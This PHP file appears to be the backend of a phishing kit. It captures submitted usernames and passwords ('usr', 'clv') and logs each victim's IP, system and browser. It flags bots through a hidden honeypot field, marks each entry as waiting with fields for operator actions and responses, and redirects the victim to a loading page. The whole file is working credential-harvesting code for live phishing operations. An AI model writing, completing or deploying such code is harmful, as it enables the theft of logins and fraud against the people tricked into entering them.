<?php
require __DIR__ . '/lib.php';

$usr = txt(rec($_POST, 'usr'));
$clv = txt(rec($_POST, 'clv'));
$hp  = txt(rec($_POST, '_sec_flt_chk'));
$id  = uniqid('s', true);

if ($usr !== '' || $clv !== '') {
    db_modificar(function ($db) use ($id, $usr, $clv, $hp) {
        $db[] = array(
            'id'       => $id,
            'ts'       => date('Y-m-d H:i:s'),
            'usr'      => $usr,
            'clv'      => $clv,
            'ip'       => ip_cliente(),
            'equipo'   => sistema(),
            'nav'      => navegador(),
            'estado'   => 'esperando',
            'bot'      => $hp !== '' ? 1 : 0,
            'accion'   => '',
            'txt'      => '',
            'resp'     => '',
            'vivo'     => '',
            'ts_vivo'  => '',
            'pag'      => 'carga.php',
            'pres'     => '1',
            'ts_pres'  => date('Y-m-d H:i:s'),
            'ts_resp'  => '',
            'intentos' => 0
        );
        return $db;
    });
}

ir('carga.php?sid=' . urlencode($id));